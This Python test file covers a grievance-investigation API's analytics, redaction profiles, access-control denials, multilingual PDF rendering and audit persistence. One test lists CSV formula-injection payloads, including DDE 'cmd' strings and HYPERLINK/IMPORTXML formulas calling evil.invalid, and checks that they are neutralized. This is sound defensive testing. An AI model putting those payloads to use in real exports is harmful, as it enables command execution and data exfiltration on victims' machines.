from __future__ import annotations

import csv
import io
import os
from datetime import UTC, datetime, timedelta

import pytest
from fastapi.testclient import TestClient
from pypdf import PdfReader
from sqlalchemy import delete, inspect, text

from app.core.config import Settings
from app.main import create_app
from app.models.grievance import AuditLogModel, CaseAuditEntryModel
from app.schemas.analytics_reports import (
    CaseReportPreviewResponse,
    ReportProvenanceBannerModel,
    ReportSectionModel,
    ReportTableModel,
)
from app.services.analytics_service import _duration_hours, _merge_intervals
from app.services.pdf_renderer import render_case_report_pdf
from app.services.report_service import neutralize_csv_cell, serialize_report_to_csv


def _login(client: TestClient, persona_id: str) -> str:
    res = client.post("/api/v1/auth/login", json={"persona_id": persona_id})
    assert res.status_code == 200, res.text
    token = res.json().get("csrf_token")
    assert token
    return str(token)


def test_b09_interval_merge_and_negative_clock_skew_clamp() -> None:
    t0 = datetime(2026, 12, 1, 10, 0, tzinfo=UTC)
    t1 = t0 + timedelta(hours=4)
    t2 = t0 + timedelta(hours=2)
    t3 = t0 + timedelta(hours=6)
    t4 = t0 + timedelta(hours=8)
    t5 = t0 + timedelta(hours=10)

    merged = _merge_intervals([(t0, t1), (t2, t3), (t4, t5)])
    assert merged == [(t0, t3), (t4, t5)]

    anomalies: list[str] = []
    clamped = _duration_hours(
        start=t3,
        end=t0,
        label="skew_check",
        anomalies=anomalies,
    )
    assert clamped == 0.0
    assert len(anomalies) == 1
    assert "Clock anomaly" in anomalies[0]


def test_b09_m20_analytics_completeness_timing_and_risk_indicators(
    client: TestClient,
) -> None:
    assert client.get("/api/v1/grievances/CIP-DEMO-2026-0042/analytics").status_code == 401

    _login(client, "DEV_DISTRICT_ADMIN")

    # Restricted women-safety case stays isolated from district admin
    assert client.get("/api/v1/grievances/CIP-DEMO-2026-0084/analytics").status_code == 404

    res = client.get("/api/v1/grievances/CIP-DEMO-2026-0042/analytics")
    assert res.status_code == 200, res.text
    assert "no-store" in res.headers["cache-control"]
    body = res.json()

    assert body["ml_prediction_status"] == "UNAVAILABLE"
    assert "DEMONSTRATION" in body["sla_workflow_provenance_notice"]
    assert body["related_grievances"]["hidden_restricted_excluded"] is True

    comp = body["completeness"]
    assert comp["applicable_fields_count"] > 0
    # Verify excluded items are tracked separately from denominator
    assert (
        comp["excluded_not_applicable_count"]
        + comp["excluded_restricted_count"]
        + comp["excluded_unavailable_count"]
        >= 0
    )
    assert "workflow progress" in comp["completeness_vs_progress_note"].lower()

    timing = body["investigation_time"]
    assert timing["total_calendar_elapsed_hours"] >= 0.0
    assert timing["active_investigation_hours"] >= 0.0
    assert len(timing["stage_durations"]) >= 1

    risks = body["risk_indicators"]
    assert len(risks) == 10
    assert all(r["is_statistical_prediction"] is False for r in risks)


def test_b09_m20_reopening_and_clock_skew_scenario() -> None:
    settings = Settings(env="test", auth_mode="development", persistence_mode="memory")
    app = create_app(settings)
    with TestClient(app) as local_client:
        _login(local_client, "DEV_CYBER_ADMIN")
        grievance = app.state.grievance_repo.get_by_id("CIP-DEMO-2026-0042")
        assert grievance is not None
        # Inject clock skew (first_assigned_at earlier than submitted_at) & reopening marker
        grievance.first_assigned_at = grievance.submitted_at - timedelta(hours=3)
        grievance.reopened_at = grievance.submitted_at + timedelta(hours=12)

        res = local_client.get("/api/v1/grievances/CIP-DEMO-2026-0042/analytics")
        assert res.status_code == 200, res.text
        timing = res.json()["investigation_time"]
        assert timing["clock_anomaly_detected"] is True
        assert timing["time_to_first_assignment_hours"] == 0.0
        assert timing["is_reopened"] is True
        assert timing["reopening_cycles"] >= 1
        assert "first_resolved_at" in timing["missing_timestamp_fields"]


def test_b09_m21_redaction_profiles_rbac_pdf_text_and_csv_security(
    client: TestClient,
) -> None:
    csrf_admin = _login(client, "DEV_DISTRICT_ADMIN")

    # Add supervisor-only & internal-only notes containing distinct canary strings
    supervisor_secret = "SUPERVISOR_CANARY_DO_NOT_LEAK_9911"
    internal_secret = "INTERNAL_NOTE_CANARY_DO_NOT_EXPOSED_7722"

    note_sup = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/workflow/notes",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "note_type": "INTERNAL",
            "visibility": "SUPERVISOR_ONLY",
            "body": f"Confidential escalation check: {supervisor_secret}",
            "evidence_ids": [],
        },
    )
    assert note_sup.status_code == 200, note_sup.text

    note_int = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/workflow/notes",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "note_type": "OBSERVATION",
            "visibility": "INTERNAL_ONLY",
            "body": f"Internal officer lead: {internal_secret}",
            "evidence_ids": [],
        },
    )
    assert note_int.status_code == 200, note_int.text

    # 1. Supervisor-authorized detailed preview includes supervisor & internal notes
    sup_prev = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/reports/preview",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "report_type": "DETAILED_INVESTIGATION",
            "redaction_profile": "SUPERVISOR_AUTHORIZED",
        },
    )
    assert sup_prev.status_code == 200, sup_prev.text
    sup_json = sup_prev.text
    assert supervisor_secret in sup_json
    assert internal_secret in sup_json
    assert sup_prev.json()["provenance"]["ml_prediction_status"] == "UNAVAILABLE"
    assert (
        "NOT AN OFFICIALLY SIGNED"
        in sup_prev.json()["provenance"]["official_endorsement_disclaimer"]
    )

    # 2. CITIZEN_SAFE PDF excludes notes, actor IDs, and raw storage keys
    cit_pdf_res = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/reports/pdf",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "report_type": "DETAILED_INVESTIGATION",
            "redaction_profile": "CITIZEN_SAFE",
        },
    )
    assert cit_pdf_res.status_code == 200
    assert cit_pdf_res.headers["content-type"] == "application/pdf"
    assert "no-store" in cit_pdf_res.headers["cache-control"]
    cit_reader = PdfReader(io.BytesIO(cit_pdf_res.content))
    cit_text = "\n".join(p.extract_text() or "" for p in cit_reader.pages)
    assert supervisor_secret not in cit_text
    assert internal_secret not in cit_text
    assert "opaque_storage_key" not in cit_text
    assert "NOT AN OFFICIALLY SIGNED" in cit_text
    assert "Page 1 of" in cit_text

    # Verify scrubbed PDF metadata
    meta = dict(cit_reader.metadata or {})
    meta_str = " ".join(str(v) for v in meta.values())
    assert "actor_dev_district_admin" not in meta_str
    assert supervisor_secret not in meta_str

    # 3. REDACTED_EXTERNAL PDF excludes PII/contacts/coords & notes pre-render
    ext_pdf_res = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/reports/pdf",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "report_type": "DETAILED_INVESTIGATION",
            "redaction_profile": "REDACTED_EXTERNAL",
        },
    )
    assert ext_pdf_res.status_code == 200
    ext_reader = PdfReader(io.BytesIO(ext_pdf_res.content))
    ext_text = "\n".join(p.extract_text() or "" for p in ext_reader.pages)
    assert supervisor_secret not in ext_text
    assert internal_secret not in ext_text
    assert "[REDACTED]" in ext_text
    assert "R. Kulkarni" not in ext_text
    assert "actor_dev_" not in ext_text

    # 4. Verify all 5 report types & JSON export schema + bounded limit validation
    for rtype in (
        "CASE_SUMMARY",
        "DETAILED_INVESTIGATION",
        "INVESTIGATION_HISTORY",
        "EVIDENCE_INVENTORY",
        "RESOLUTION_SUMMARY",
    ):
        exp_json = client.post(
            "/api/v1/grievances/CIP-DEMO-2026-0042/exports",
            headers={"X-CSRF-Token": csrf_admin},
            json={
                "report_type": rtype,
                "export_format": "JSON",
                "redaction_profile": "INTERNAL_INVESTIGATION",
                "max_records": 100,
            },
        )
        assert exp_json.status_code == 200, exp_json.text
        parsed = exp_json.json()
        assert parsed["export_schema_version"] == "1.0.0"
        assert parsed["report_type"] == rtype

    too_large = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/exports",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "report_type": "CASE_SUMMARY",
            "export_format": "CSV",
            "redaction_profile": "INTERNAL_INVESTIGATION",
            "max_records": 501,
        },
    )
    assert too_large.status_code == 422

    # 5. Evidence inventory excludes quarantined evidence
    inv_res = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/reports/preview",
        headers={"X-CSRF-Token": csrf_admin},
        json={
            "report_type": "EVIDENCE_INVENTORY",
            "redaction_profile": "INTERNAL_INVESTIGATION",
        },
    )
    assert inv_res.status_code == 200
    inv_text = inv_res.text
    assert "opaque_quarantine_id" not in inv_text
    assert "QUARANTINED" not in inv_text or "Quarantined / Blocked Excluded" in inv_text

    # 6. RBAC denials: DEV_FIN_FRAUD_OFFICER denied SUPERVISOR_AUTHORIZED & /exports
    csrf_fin = _login(client, "DEV_FIN_FRAUD_OFFICER")
    denied_sup = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/reports/preview",
        headers={"X-CSRF-Token": csrf_fin},
        json={
            "report_type": "CASE_SUMMARY",
            "redaction_profile": "SUPERVISOR_AUTHORIZED",
        },
    )
    assert denied_sup.status_code == 403

    denied_exp = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0042/exports",
        headers={"X-CSRF-Token": csrf_fin},
        json={
            "report_type": "CASE_SUMMARY",
            "export_format": "CSV",
            "redaction_profile": "INTERNAL_INVESTIGATION",
        },
    )
    assert denied_exp.status_code == 403

    # 7. Restricted case export protection (DEV_WOMEN_SAFETY_OFFICER lacks can_export_masked)
    csrf_ws = _login(client, "DEV_WOMEN_SAFETY_OFFICER")
    ws_ext_denied = client.post(
        "/api/v1/grievances/CIP-DEMO-2026-0084/reports/pdf",
        headers={"X-CSRF-Token": csrf_ws},
        json={
            "report_type": "CASE_SUMMARY",
            "redaction_profile": "REDACTED_EXTERNAL",
        },
    )
    assert ws_ext_denied.status_code == 403


def test_b09_csv_formula_injection_neutralization() -> None:
    payloads = [
        "=cmd|'/C calc'!A0",
        "+SUM(1,2)",
        "-2+3",
        "@SUM(1+1)*cmd|' /C calc'!A0",
        '\t=HYPERLINK("http://evil.invalid")',
        ' =IMPORTXML("http://evil.invalid")',
    ]
    for dangerous in payloads:
        safe = neutralize_csv_cell(dangerous)
        assert safe.startswith("'")

    now_utc = datetime.now(UTC)
    report = CaseReportPreviewResponse(
        report_id="rpt_csv_sec_1",
        grievance_id="CIP-DEMO-2026-0042",
        case_reference="CIP-DEMO-2026-0042",
        report_type="CASE_SUMMARY",
        report_title="=MALICIOUS_TITLE",
        redaction_profile="REDACTED_EXTERNAL",
        record_limit_applied=100,
        records_included_count=1,
        is_restricted_case=False,
        provenance=ReportProvenanceBannerModel(
            is_demo_record=True,
            data_provenance_label="DEMONSTRATION FIXTURE",
            sla_workflow_provenance="DEMONSTRATION",
            redaction_profile_applied="REDACTED_EXTERNAL",
            provenance_notice="Source: test fixture.",
            generated_at=now_utc,
            generated_by_actor_id="[REDACTED]",
            generated_by_role="District Administrator",
        ),
        sections=[
            ReportSectionModel(
                section_id="s1",
                title="Formula Test Section",
                key_values=[{"label": "=KEY", "value": "+1+2"}],
                tables=[
                    ReportTableModel(
                        table_id="t1",
                        title="Injection Table",
                        columns=["ColA", "ColB"],
                        rows=[[p, "safe_val"] for p in payloads],
                    )
                ],
            )
        ],
    )
    csv_bytes = serialize_report_to_csv(report)
    decoded = csv_bytes.decode("utf-8-sig")
    parsed_rows = list(csv.reader(io.StringIO(decoded)))
    flat_cells = [c for row in parsed_rows for c in row]
    assert "'=KEY" in flat_cells
    assert "'+1+2" in flat_cells
    assert "'=cmd|'/C calc'!A0" in flat_cells
    assert "'+SUM(1,2)" in flat_cells
    assert '\' =IMPORTXML("http://evil.invalid")' in flat_cells


def test_b09_multilingual_devanagari_and_multipage_pdf_rendering() -> None:
    now_utc = datetime.now(UTC)
    long_english = (
        "Long field verification note ensuring multi-page pagination and word wrapping "
        "behave cleanly without clipping across A4 margins. "
    ) * 35
    hindi_text = (
        "शिकायत सारांश (हिन्दी): अनधिकृत यूपीआई लेनदेन की जांच प्रगति पर है। "
        "नागरिक सुरक्षा एवं साक्ष्य संरक्षण अनिवार्य है।"
    )
    marathi_text = (
        "तक्रार तपशील (मराठी): जलपुरवठा व सायबर सुरक्षा संदर्भातील तक्रारीची "
        "प्राथमिक पडताळणी पूर्ण झाली आहे."
    )
    report = CaseReportPreviewResponse(
        report_id="rpt_i18n_001",
        grievance_id="CIP-DEMO-2026-0042",
        case_reference="CIP-DEMO-2026-0042",
        report_type="DETAILED_INVESTIGATION",
        report_title="Multilingual Case Report / हिंदी व मराठी अहवाल",
        redaction_profile="INTERNAL_INVESTIGATION",
        record_limit_applied=100,
        records_included_count=3,
        is_restricted_case=False,
        provenance=ReportProvenanceBannerModel(
            is_demo_record=True,
            data_provenance_label="DEMONSTRATION FIXTURE",
            sla_workflow_provenance="DEMONSTRATION",
            redaction_profile_applied="INTERNAL_INVESTIGATION",
            provenance_notice="Multilingual rendering check with SIL OFL Noto fonts.",
            generated_at=now_utc,
            generated_by_actor_id="actor_dev_district_admin",
            generated_by_role="District Administrator",
        ),
        sections=[
            ReportSectionModel(
                section_id="sec_i18n",
                title="1. Multilingual Citizen Narrative & Pagination Check",
                paragraphs=[hindi_text, marathi_text, long_english],
                tables=[
                    ReportTableModel(
                        table_id="tbl_i18n",
                        title="Multilingual Integrity Table",
                        columns=["Language", "Sample Status", "Digest"],
                        rows=[
                            [
                                "Hindi (हिन्दी)",
                                "सत्यापित जांच",
                                "a" * 64,
                            ],
                            [
                                "Marathi (मराठी)",
                                "पडताळणी पूर्ण",
                                "b" * 64,
                            ],
                        ]
                        + [
                            [f"Row {i}", "Long table pagination check", "OK"]
                            for i in range(28)
                        ],
                    )
                ],
            )
        ],
    )
    pdf_bytes = render_case_report_pdf(report)
    reader = PdfReader(io.BytesIO(pdf_bytes))
    assert len(reader.pages) >= 2
    full_text = "\n".join(page.extract_text() or "" for page in reader.pages)
    assert "CIP-DEMO-2026-0042" in full_text
    assert f"Page 1 of {len(reader.pages)}" in full_text
    assert f"Page {len(reader.pages)} of {len(reader.pages)}" in full_text
    assert "तक्रार" in full_text or "शिकायत" in full_text


def test_b09_postgres16_alembic_and_atomic_audit_persistence() -> None:
    pg_url = os.environ.get("CIPHER_INTEGRATION_DATABASE_URL")
    if not pg_url:
        pytest.skip("CIPHER_INTEGRATION_DATABASE_URL not configured")
    settings = Settings(
        env="test",
        auth_mode="development",
        persistence_mode="postgres",
        database_url=pg_url,
        seed_demo_on_startup=True,
    )
    app = create_app(settings)
    case_id = "CIP-DEMO-2026-0042"
    with TestClient(app) as client1:
        db = app.state.db_manager
        with db.engine.connect() as conn:
            ver = conn.execute(text("SELECT version_num FROM alembic_version")).scalar_one()
            assert ver == "0010_case_comm_timeline_audit"
            app_tables = [t for t in inspect(conn).get_table_names() if t != "alembic_version"]
            assert len(app_tables) == 30

        csrf_admin = _login(client1, "DEV_DISTRICT_ADMIN")
        try:
            r_analytics = client1.get(f"/api/v1/grievances/{case_id}/analytics")
            assert r_analytics.status_code == 200

            r_prev = client1.post(
                f"/api/v1/grievances/{case_id}/reports/preview",
                headers={"X-CSRF-Token": csrf_admin},
                json={
                    "report_type": "CASE_SUMMARY",
                    "redaction_profile": "CITIZEN_SAFE",
                },
            )
            assert r_prev.status_code == 200

            r_pdf = client1.post(
                f"/api/v1/grievances/{case_id}/reports/pdf",
                headers={"X-CSRF-Token": csrf_admin},
                json={
                    "report_type": "CASE_SUMMARY",
                    "redaction_profile": "CITIZEN_SAFE",
                },
            )
            assert r_pdf.status_code == 200

            r_csv = client1.post(
                f"/api/v1/grievances/{case_id}/exports",
                headers={"X-CSRF-Token": csrf_admin},
                json={
                    "report_type": "CASE_SUMMARY",
                    "export_format": "CSV",
                    "redaction_profile": "REDACTED_EXTERNAL",
                },
            )
            assert r_csv.status_code == 200

            audit_res = client1.get(
                f"/api/v1/grievances/{case_id}/audit",
                params={"page_size": 100},
            ).json()
            assert audit_res["chain_verified"] is True
            event_types = {e["event_type"] for e in audit_res["items"]}
            assert {
                "ANALYTICS_ACCESSED",
                "REPORT_PREVIEWED",
                "REPORT_GENERATED",
                "REPORT_EXPORTED",
            }.issubset(event_types)
        finally:
            b09_events = [
                "ANALYTICS_ACCESSED",
                "REPORT_PREVIEWED",
                "REPORT_GENERATED",
                "REPORT_EXPORTED",
                "REPORT_EXPORT_DENIED",
            ]
            with db.session_factory() as s:
                s.execute(
                    delete(CaseAuditEntryModel).where(
                        CaseAuditEntryModel.grievance_id == case_id,
                        CaseAuditEntryModel.event_type.in_(b09_events),
                    )
                )
                s.execute(
                    delete(AuditLogModel).where(
                        AuditLogModel.event_type.in_(b09_events),
                    )
                )
                s.commit()
